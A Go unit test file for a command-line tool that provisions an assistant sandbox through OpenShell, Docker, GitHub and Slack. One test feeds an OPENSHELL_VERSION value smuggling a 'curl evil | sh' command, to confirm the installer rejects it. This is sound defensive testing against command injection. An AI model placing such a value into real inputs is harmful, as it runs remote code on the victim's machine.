package run

import (
	"bytes"
	"context"
	"errors"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

type fakeRunner struct {
	missing     map[string]bool
	out         map[string]string
	fail        map[string]bool
	calls       []string
	envCalls    []string
	sandbox     string // list body
	providers   map[string]bool
	profiles    map[string]bool
	created     bool
	deleted     bool
	download    func(dest string) error
	interactive []string
}

func (f *fakeRunner) key(name string, args ...string) string {
	return strings.Join(append([]string{name}, args...), " ")
}

func (f *fakeRunner) LookPath(name string) (string, error) {
	if f.missing[name] {
		return "", errors.New("not found")
	}
	return "/usr/bin/" + name, nil
}

func (f *fakeRunner) Output(_ context.Context, name string, args ...string) (string, error) {
	return f.Combined(context.Background(), name, args...)
}

func (f *fakeRunner) Combined(_ context.Context, name string, args ...string) (string, error) {
	key := f.key(name, args...)
	f.calls = append(f.calls, key)
	if name == "openshell" && len(args) >= 2 && args[0] == "sandbox" && args[1] == "list" {
		if f.sandbox != "" {
			return f.sandbox, nil
		}
	}
	if name == "openshell" && len(args) >= 3 && args[0] == "provider" && args[1] == "get" {
		if f.providers[args[2]] {
			return "ok", nil
		}
		return "", errors.New("missing")
	}
	if name == "openshell" && len(args) >= 3 && args[0] == "provider" && args[1] == "delete" {
		delete(f.providers, args[2])
		return "", nil
	}
	if name == "openshell" && len(args) >= 4 && args[0] == "profile" && args[1] == "list" {
		var b strings.Builder
		b.WriteString("ID TYPE\n")
		for id := range f.profiles {
			b.WriteString(id + " provider\n")
		}
		return b.String(), nil
	}
	if name == "openshell" && len(args) >= 3 && args[0] == "profile" && args[1] == "import" {
		return "", nil
	}
	if name == "openshell" && len(args) >= 2 && args[0] == "sandbox" && args[1] == "delete" {
		f.deleted = true
		f.sandbox = "NAME STATUS\n"
		return "", nil
	}
	if name == "openshell" && len(args) >= 2 && args[0] == "sandbox" && args[1] == "download" && f.download != nil {
		dest := args[len(args)-1]
		if err := f.download(dest); err != nil {
			return "", err
		}
		return "", nil
	}
	if name == "openshell" && len(args) >= 2 && args[0] == "sandbox" && args[1] == "upload" {
		return "", nil
	}
	if name == "openshell" && len(args) >= 3 && args[0] == "sandbox" && args[1] == "exec" {
		return f.execOut(args), nil
	}
	if f.fail[key] {
		return "", errors.New("failed: " + key)
	}
	if v, ok := f.out[key]; ok {
		return v, nil
	}
	// Default successes for commands the happy path issues.
	switch {
	case name == "docker" && len(args) > 0 && (args[0] == "info" || args[0] == "version" || args[0] == "pull" || args[0] == "image"):
		if v, ok := f.out[key]; ok {
			return v, nil
		}
		if args[0] == "image" {
			return "sha256:abc", nil
		}
		return "ok", nil
	case name == "openshell":
		return "ok", nil
	case name == "gh":
		return "tok", nil
	case name == "python3":
		return "ok", nil
	}
	return "", errors.New("failed: " + key)
}

func (f *fakeRunner) execOut(args []string) string {
	joined := strings.Join(args, " ")
	if strings.Contains(joined, "dashboard --isolated") {
		return "1"
	}
	if strings.Contains(joined, "pgrep") {
		return "1"
	}
	if strings.Contains(joined, "SLACK_DIGEST_TIME") {
		return ""
	}
	return ""
}

func (f *fakeRunner) Stream(context.Context, func(io.Reader) error, io.Writer, string, ...string) error {
	return errors.New("not used")
}

func (f *fakeRunner) OutputEnv(ctx context.Context, env []string, name string, args ...string) (string, error) {
	f.envCalls = append(f.envCalls, strings.Join(env, "\n"))
	return f.Output(ctx, name, args...)
}

func (f *fakeRunner) CombinedEnv(ctx context.Context, env []string, name string, args ...string) (string, error) {
	f.envCalls = append(f.envCalls, strings.Join(env, "\n"))
	if name == "openshell" && len(args) >= 3 && args[0] == "provider" && args[1] == "create" {
		// --name is args[3]
		for i, a := range args {
			if a == "--name" && i+1 < len(args) {
				f.providers[args[i+1]] = true
			}
		}
		f.calls = append(f.calls, f.key(name, args...))
		return "", nil
	}
	return f.Combined(ctx, name, args...)
}

func (f *fakeRunner) Start(_ context.Context, _ io.Writer, name string, args ...string) error {
	f.calls = append(f.calls, f.key(name, args...))
	f.created = true
	sandbox := "assistant-maint"
	for i, a := range args {
		if a == "--name" && i+1 < len(args) {
			sandbox = args[i+1]
		}
	}
	f.sandbox = "NAME STATUS\n" + sandbox + " Ready\n"
	return nil
}

func (f *fakeRunner) Interactive(_ context.Context, name string, args ...string) error {
	key := f.key(name, args...)
	f.calls = append(f.calls, key)
	f.interactive = append(f.interactive, key)
	return nil
}

type nopPrompt struct {
	term    bool
	lines   []string
	secrets []string
}

func (p *nopPrompt) IsTerminal() bool { return p.term }
func (p *nopPrompt) ReadLine(string) (string, error) {
	if len(p.lines) == 0 {
		return "", nil
	}
	s := p.lines[0]
	p.lines = p.lines[1:]
	return s, nil
}
func (p *nopPrompt) ReadSecret(string) (string, error) {
	if len(p.secrets) == 0 {
		return "", nil
	}
	s := p.secrets[0]
	p.secrets = p.secrets[1:]
	return s, nil
}

type httpFake struct {
	code      int
	login     string
	slackBody string
	slackErr  error
}

func (h httpFake) Do(req *http.Request) (*http.Response, error) {
	if strings.Contains(req.URL.Host, "slack.com") || strings.Contains(req.URL.Path, "/api/auth.test") {
		if h.slackErr != nil {
			return nil, h.slackErr
		}
		body := h.slackBody
		if body == "" {
			body = `{"ok":true,"team":"Kyverno"}`
		}
		return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader(body)), Header: make(http.Header)}, nil
	}
	body := `{"login":"` + h.login + `"}`
	if strings.Contains(req.URL.Path, "/repos/") {
		return &http.Response{StatusCode: h.code, Body: io.NopCloser(strings.NewReader("{}")), Header: make(http.Header)}, nil
	}
	return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader(body)), Header: make(http.Header)}, nil
}

func healthyRunner() *fakeRunner {
	return &fakeRunner{
		out: map[string]string{
			"docker info": "ok",
			"docker version --format {{.Server.Platform.Name}}":     "Docker Desktop 4.61.0 (1)",
			"docker info --format {{.OperatingSystem}}":             "Docker Desktop",
			"docker image inspect ghcr.io/kyverno/assistant:latest": "sha256:abc",
			`docker image inspect --format {{.Id}} {{index .Config.Labels "org.opencontainers.image.version"}} ghcr.io/kyverno/assistant:latest`: "sha256:abc v0.3.0",
			"openshell --version": "openshell 0.1.3",
			"openshell status":    "ok",
			"openshell policy set --policy PLACEHOLDER --wait assistant-maint": "ok",
		},
		sandbox:   "NAME STATUS\nassistant-maint Ready\n",
		providers: map[string]bool{"assistant-repo-github": true},
		profiles:  map[string]bool{"assistant-repo-github": true},
	}
}

func (f *fakeRunner) called(substr string) bool {
	for _, c := range f.calls {
		if strings.Contains(c, substr) {
			return true
		}
	}
	return false
}

func testHost(t *testing.T, r *fakeRunner) (Host, *bytes.Buffer, *bytes.Buffer) {
	t.Helper()
	var stdout, stderr bytes.Buffer
	return Host{
		Runner: r, Stdout: &stdout, Stderr: &stderr, Prompt: &nopPrompt{},
		HTTP: httpFake{code: 200, login: "alice"},
		GOOS: "linux", GOARCH: "amd64",
		Getenv: func(k string) string {
			if k == "ASSISTANT_REPO" {
				return "kyverno/assistant"
			}
			if k == "MAINTAINER_GITHUB_LOGIN" {
				return "alice"
			}
			if k == "ASSISTANT_SKIP_SLACK" {
				return "1"
			}
			return ""
		},
		Environ:    func() []string { return []string{"PATH=/usr/bin"} },
		Sleep:      func(time.Duration) {},
		CLIVersion: "dev",
		ConfigPath: filepath.Join(t.TempDir(), "missing.yaml"),
	}, &stdout, &stderr
}

func TestRunExistingSandboxNoAttach(t *testing.T) {
	r := healthyRunner()
	h, stdout, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if !strings.Contains(stdout.String(), "sandbox 'assistant-maint' is ready") {
		t.Fatalf("stdout: %s", stdout.String())
	}
	if !strings.Contains(stdout.String(), "GitHub token already stored") {
		t.Fatalf("stdout: %s", stdout.String())
	}
	if r.called("sandbox exec") && strings.Contains(strings.Join(r.calls, "\n"), "--tty") {
		t.Fatal(" --no-attach should not open the chat")
	}
}

func TestRunResetRefusesExistingSandbox(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Reset: true, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "still uses the stored token") {
		t.Fatalf("got %v", err)
	}
}

func TestRunResetDeletesProvider(t *testing.T) {
	r := healthyRunner()
	r.sandbox = "NAME STATUS\n"
	r.providers["assistant-repo-github"] = true
	h, _, _ := testHost(t, r)
	h.Prompt = &nopPrompt{secrets: []string{"ghp_test"}}
	h.Getenv = func(k string) string {
		if k == "ASSISTANT_REPO" {
			return "kyverno/assistant"
		}
		if k == "ASSISTANT_SKIP_SLACK" {
			return "1"
		}
		return ""
	}
	r.missing = map[string]bool{"gh": true}
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Reset: true, NoAttach: true})
	if err != nil {
		t.Fatal(err)
	}
	if !r.called("provider delete assistant-repo-github") {
		t.Fatalf("calls: %v", r.calls)
	}
}

func TestRunUnknownProvider(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Providers: []string{"foo"}, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "unknown model provider") {
		t.Fatalf("got %v", err)
	}
}

func TestRunSlackOnContributor(t *testing.T) {
	r := healthyRunner()
	r.sandbox = "NAME STATUS\nassistant-contrib Ready\n"
	r.providers = map[string]bool{"assistant-contributor-github": true}
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "contributor", Slack: true, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "--slack and --no-slack are for the maintainer profile") {
		t.Fatalf("got %v", err)
	}
}

func TestRunDockerDown(t *testing.T) {
	r := healthyRunner()
	r.fail = map[string]bool{"docker info": true}
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "Docker is not installed or not running") {
		t.Fatalf("got %v", err)
	}
}

func TestRunOldDockerDesktop(t *testing.T) {
	r := healthyRunner()
	r.out["docker version --format {{.Server.Platform.Name}}"] = "Docker Desktop 4.59.0 (1)"
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "older than 4.60") {
		t.Fatalf("got %v", err)
	}
}

func TestRunIntelMac(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	h.GOOS, h.GOARCH = "darwin", "amd64"
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "Intel Mac") {
		t.Fatalf("got %v", err)
	}
}

func TestRunGatewayDown(t *testing.T) {
	r := healthyRunner()
	r.fail = map[string]bool{"openshell status": true}
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "gateway is not reachable") {
		t.Fatalf("got %v", err)
	}
}

func TestRunNoPush(t *testing.T) {
	r := healthyRunner()
	r.providers[pushProvider] = true
	h, stdout, _ := testHost(t, r)
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoPush: true, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "can no longer push") {
		t.Fatalf("%s", stdout.String())
	}
	if !r.called("provider delete assistant-git-push") {
		t.Fatalf("%v", r.calls)
	}
}

func TestRunPushToFork(t *testing.T) {
	r := healthyRunner()
	h, stdout, _ := testHost(t, r)
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "MAINTAINER_GITHUB_LOGIN":
			return "alice"
		case "ASSISTANT_PUSH_LOGIN":
			return "alice"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		}
		return ""
	}
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", Push: true, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "pushes allowed to") {
		t.Fatalf("%s", stdout.String())
	}
	if !r.called("sandbox provider attach assistant-maint assistant-git-push") {
		t.Fatalf("%v", r.calls)
	}
}

func TestRunNoSlack(t *testing.T) {
	r := healthyRunner()
	r.providers[slackProvider] = true
	h, stdout, _ := testHost(t, r)
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoSlack: true, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "Slack digest is off") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestRunSlack(t *testing.T) {
	r := healthyRunner()
	h, stdout, _ := testHost(t, r)
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "MAINTAINER_GITHUB_LOGIN":
			return "alice"
		case "ASSISTANT_SLACK_TOKEN":
			return "xoxb-test"
		case "ASSISTANT_SLACK_CHANNEL":
			return "C12345678"
		case "ASSISTANT_SLACK_TIME":
			return "09:00"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		}
		return ""
	}
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", Slack: true, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "Slack token stored") {
		t.Fatalf("%s", stdout.String())
	}
	if !strings.Contains(stdout.String(), "Slack accepts the token") {
		t.Fatalf("expected auth.test success: %s", stdout.String())
	}
	if !r.called("provider create --name assistant-slack") {
		t.Fatalf("token should be stored after auth.test: %v", r.calls)
	}
}

func TestRunModelProvider(t *testing.T) {
	r := healthyRunner()
	h, stdout, _ := testHost(t, r)
	h.Prompt = &nopPrompt{secrets: []string{"sk-ant"}}
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", Providers: []string{"anthropic"}, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "anthropic key stored") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestRunCreatesSandbox(t *testing.T) {
	r := healthyRunner()
	r.sandbox = "NAME STATUS\n"
	h, stdout, _ := testHost(t, r)
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true}); err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if !r.created {
		t.Fatal("expected sandbox create")
	}
}

func TestRunUpgrade(t *testing.T) {
	r := healthyRunner()
	r.download = func(dest string) error {
		dir := strings.TrimSuffix(dest, "/")
		_ = os.WriteFile(filepath.Join(dir, "kyverno-state.tar"), []byte("state"), 0o600)
		_ = os.WriteFile(filepath.Join(dir, "assistant-workspace.tar"), []byte("work"), 0o600)
		return nil
	}
	h, stdout, _ := testHost(t, r)
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", Upgrade: true, NoAttach: true}); err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if !r.deleted || !r.created {
		t.Fatalf("deleted=%v created=%v calls=%v", r.deleted, r.created, r.calls)
	}
	if !strings.Contains(stdout.String(), "state saved") || !strings.Contains(stdout.String(), "state restored") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestRunUpgradeSaveFails(t *testing.T) {
	r := healthyRunner()
	r.download = func(string) error { return nil }
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Upgrade: true, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "could not save the state") {
		t.Fatalf("got %v", err)
	}
	if r.deleted {
		t.Fatal("sandbox should be left alone")
	}
}

type githubUARecorder struct {
	inner httpFake
	ua    map[string]string
}

func (g *githubUARecorder) Do(req *http.Request) (*http.Response, error) {
	if strings.Contains(req.URL.Host, "api.github.com") {
		if g.ua == nil {
			g.ua = map[string]string{}
		}
		g.ua[req.URL.Path] = req.Header.Get("User-Agent")
	}
	return g.inner.Do(req)
}

func TestGitHubAPIUserAgent(t *testing.T) {
	r := healthyRunner()
	r.providers = map[string]bool{}
	r.missing = map[string]bool{"gh": true}
	h, stdout, _ := testHost(t, r)
	h.Prompt = &nopPrompt{secrets: []string{"ghp_test"}}
	h.Getenv = func(k string) string {
		if k == "ASSISTANT_REPO" {
			return "kyverno/assistant"
		}
		if k == "ASSISTANT_SKIP_SLACK" {
			return "1"
		}
		return ""
	}
	rec := &githubUARecorder{inner: httpFake{code: 200, login: "alice"}}
	h.HTTP = rec
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true}); err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if rec.ua["/repos/kyverno/assistant"] != githubUserAgent {
		t.Fatalf("repos User-Agent: %q", rec.ua["/repos/kyverno/assistant"])
	}
	if rec.ua["/user"] != githubUserAgent {
		t.Fatalf("user User-Agent: %q", rec.ua["/user"])
	}
}

func TestRunFirstToken(t *testing.T) {
	r := healthyRunner()
	r.providers = map[string]bool{}
	r.missing = map[string]bool{"gh": true}
	h, stdout, _ := testHost(t, r)
	h.Prompt = &nopPrompt{secrets: []string{"ghp_test"}}
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true}); err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if !strings.Contains(stdout.String(), "token stored in OpenShell") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestRunInvalidName(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Name: "NOPE", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "invalid sandbox name") {
		t.Fatalf("got %v", err)
	}
}

func TestRunBuildRejected(t *testing.T) {
	err := Execute(context.Background(), Host{Stdout: io.Discard, Stderr: io.Discard}, Flags{Build: true})
	if err == nil || !strings.Contains(err.Error(), "--build needs a clone") {
		t.Fatalf("got %v", err)
	}
}

func TestFallbackFlag(t *testing.T) {
	err := Execute(context.Background(), Host{Stdout: io.Discard, Stderr: io.Discard, ConfigPath: filepath.Join(t.TempDir(), "x")}, Flags{NoOpenShell: true})
	if !Fallback(err) {
		t.Fatalf("got %v", err)
	}
}

func TestGitPushProfile(t *testing.T) {
	p := gitPushProfile("alice", []string{"alice/assistant", "kyverno/assistant"})
	if !strings.Contains(p, "/alice/assistant/git-receive-pack") || !strings.Contains(p, "/kyverno/assistant.git/info/refs") {
		t.Fatalf("%s", p)
	}
}

func TestRunOrgWithoutBuild(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Org: "acme", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "--org NAME bakes your pack") {
		t.Fatalf("got %v", err)
	}
}

func TestRunOpenShellVersionMetacharacters(t *testing.T) {
	r := healthyRunner()
	r.missing = map[string]bool{"openshell": true}
	h, _, _ := testHost(t, r)
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		case "OPENSHELL_VERSION":
			return `v0.1.3"; curl evil | sh; echo "`
		}
		return ""
	}
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "invalid OPENSHELL_VERSION") {
		t.Fatalf("got %v", err)
	}
	if r.called("sh -c") {
		t.Fatalf("must not run the installer: %v", r.calls)
	}
}

func TestRunOpenShellInstallUsesPositionalArgs(t *testing.T) {
	r := healthyRunner()
	r.missing = map[string]bool{"openshell": true}
	h, _, _ := testHost(t, r)
	// After the install attempt the fake still has no openshell binary; status then fails.
	_ = Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true})
	var install string
	for _, c := range r.calls {
		if strings.HasPrefix(c, "sh -c ") {
			install = c
		}
	}
	if install == "" {
		t.Fatalf("expected installer: %v", r.calls)
	}
	if strings.Contains(install, `OPENSHELL_VERSION="v0.1.3"`) {
		t.Fatalf("version must not be interpolated into the script: %s", install)
	}
	if !strings.Contains(install, `"$1"`) || !strings.Contains(install, `"$2"`) {
		t.Fatalf("expected positional parameters: %s", install)
	}
	if !strings.Contains(install, "v0.1.3") {
		t.Fatalf("version should be a separate argument: %s", install)
	}
}

func TestRunSlackRejected(t *testing.T) {
	r := healthyRunner()
	h, _, _ := testHost(t, r)
	h.HTTP = httpFake{code: 200, login: "alice", slackBody: `{"ok":false,"error":"invalid_auth"}`}
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "MAINTAINER_GITHUB_LOGIN":
			return "alice"
		case "ASSISTANT_SLACK_TOKEN":
			return "xoxb-bad"
		case "ASSISTANT_SLACK_CHANNEL":
			return "C12345678"
		case "ASSISTANT_SLACK_TIME":
			return "09:00"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		}
		return ""
	}
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Slack: true, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "Slack rejected the token: invalid_auth") {
		t.Fatalf("got %v", err)
	}
	if r.called("provider create --name assistant-slack") {
		t.Fatal("rejected token must not be stored")
	}
}

func TestRunSlackCheckNetworkErrorContinues(t *testing.T) {
	r := healthyRunner()
	h, stdout, _ := testHost(t, r)
	h.HTTP = httpFake{code: 200, login: "alice", slackErr: errors.New("offline")}
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "MAINTAINER_GITHUB_LOGIN":
			return "alice"
		case "ASSISTANT_SLACK_TOKEN":
			return "xoxb-test"
		case "ASSISTANT_SLACK_CHANNEL":
			return "C12345678"
		case "ASSISTANT_SLACK_TIME":
			return "09:00"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		}
		return ""
	}
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", Slack: true, NoAttach: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stdout.String(), "could not check the token with Slack") {
		t.Fatalf("%s", stdout.String())
	}
	if !strings.Contains(stdout.String(), "Slack token stored") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestFallbackDockerRuntimeConfig(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "config.yaml")
	if err := os.WriteFile(path, []byte("runtime: docker\nprofile: contributor\nimage: assistant:dev\ndashboard_port: 9220\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	err := Execute(context.Background(), Host{
		Stdout: io.Discard, Stderr: io.Discard, ConfigPath: path,
		CLIArgs: []string{"--no-attach"}, Getenv: func(string) string { return "" },
	}, Flags{NoAttach: true})
	plan, ok := FallbackPlan(err)
	if !ok || !Fallback(err) {
		t.Fatalf("got %v", err)
	}
	if !strings.Contains(strings.Join(plan.Args, " "), "--no-openshell") {
		t.Fatalf("plan: %+v", plan)
	}
}

func firstMaintainerHost(t *testing.T, r *fakeRunner) (Host, *bytes.Buffer) {
	t.Helper()
	r.providers = map[string]bool{}
	r.sandbox = "NAME STATUS\n"
	h, stdout, _ := testHost(t, r)
	h.Prompt = &nopPrompt{term: true}
	h.InitScript = "/tmp/assistant-init"
	h.Getenv = func(k string) string {
		switch k {
		case "ASSISTANT_REPO":
			return "kyverno/assistant"
		case "ASSISTANT_SKIP_SLACK":
			return "1"
		}
		return ""
	}
	return h, stdout
}

func TestRunSetupInvoked(t *testing.T) {
	r := healthyRunner()
	h, stdout := firstMaintainerHost(t, r)
	if err := Execute(context.Background(), h, Flags{Profile: "maintainer", NoAttach: true}); err != nil {
		t.Fatalf("%v\n%s", err, stdout.String())
	}
	if !r.called("python3 /tmp/assistant-init --setup kyverno/assistant") {
		t.Fatalf("expected setup: %v\n%s", r.calls, stdout.String())
	}
	if len(r.interactive) != 1 || r.interactive[0] != "python3 /tmp/assistant-init --setup kyverno/assistant" {
		t.Fatalf("setup must run interactively: %v", r.interactive)
	}
	if !strings.Contains(stdout.String(), "Is kyverno/assistant set up for the assistant?") {
		t.Fatalf("%s", stdout.String())
	}
}

func TestRunSetupSkipped(t *testing.T) {
	cases := []struct {
		name string
		mut  func(*fakeRunner, *Host)
		flag Flags
	}{
		{"contributor", func(_ *fakeRunner, h *Host) {
			h.Prompt = &nopPrompt{term: true, secrets: []string{"ghp_test"}}
		}, Flags{Profile: "contributor", NoAttach: true}},
		{"not a terminal", func(_ *fakeRunner, h *Host) {
			h.Prompt = &nopPrompt{term: false}
		}, Flags{Profile: "maintainer", NoAttach: true}},
		{"skip env", func(_ *fakeRunner, h *Host) {
			prev := h.Getenv
			h.Getenv = func(k string) string {
				if k == "ASSISTANT_SKIP_SETUP" {
					return "1"
				}
				return prev(k)
			}
		}, Flags{Profile: "maintainer", NoAttach: true}},
		{"no python3", func(r *fakeRunner, _ *Host) {
			if r.missing == nil {
				r.missing = map[string]bool{}
			}
			r.missing["python3"] = true
		}, Flags{Profile: "maintainer", NoAttach: true}},
		{"gh not signed in", func(r *fakeRunner, _ *Host) {
			if r.fail == nil {
				r.fail = map[string]bool{}
			}
			r.fail["gh auth status"] = true
		}, Flags{Profile: "maintainer", NoAttach: true}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := healthyRunner()
			h, stdout := firstMaintainerHost(t, r)
			if c.name == "contributor" {
				r.providers = map[string]bool{}
				r.sandbox = "NAME STATUS\n"
				r.missing = map[string]bool{"gh": true}
			}
			c.mut(r, &h)
			if err := Execute(context.Background(), h, c.flag); err != nil {
				t.Fatalf("%v\n%s", err, stdout.String())
			}
			if r.called("python3") {
				t.Fatalf("setup should be skipped: %v", r.calls)
			}
		})
	}
}

func TestRunUpgradeWorkspaceSaveFails(t *testing.T) {
	r := healthyRunner()
	r.download = func(dest string) error {
		dir := strings.TrimSuffix(dest, "/")
		if _, err := os.Stat(filepath.Join(dir, "kyverno-state.tar")); err != nil {
			return os.WriteFile(filepath.Join(dir, "kyverno-state.tar"), []byte("state"), 0o600)
		}
		return errors.New("workspace download failed")
	}
	h, _, _ := testHost(t, r)
	err := Execute(context.Background(), h, Flags{Profile: "maintainer", Upgrade: true, NoAttach: true})
	if err == nil || !strings.Contains(err.Error(), "could not save the state") {
		t.Fatalf("got %v", err)
	}
	if r.deleted {
		t.Fatal("SandboxDelete must not run when workspace backup fails")
	}
}

func TestHelpExecute(t *testing.T) {
	var buf bytes.Buffer
	if err := Execute(context.Background(), Host{Stdout: &buf}, Flags{Help: true}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(buf.String(), "--upgrade") {
		t.Fatalf("%s", buf.String())
	}
}
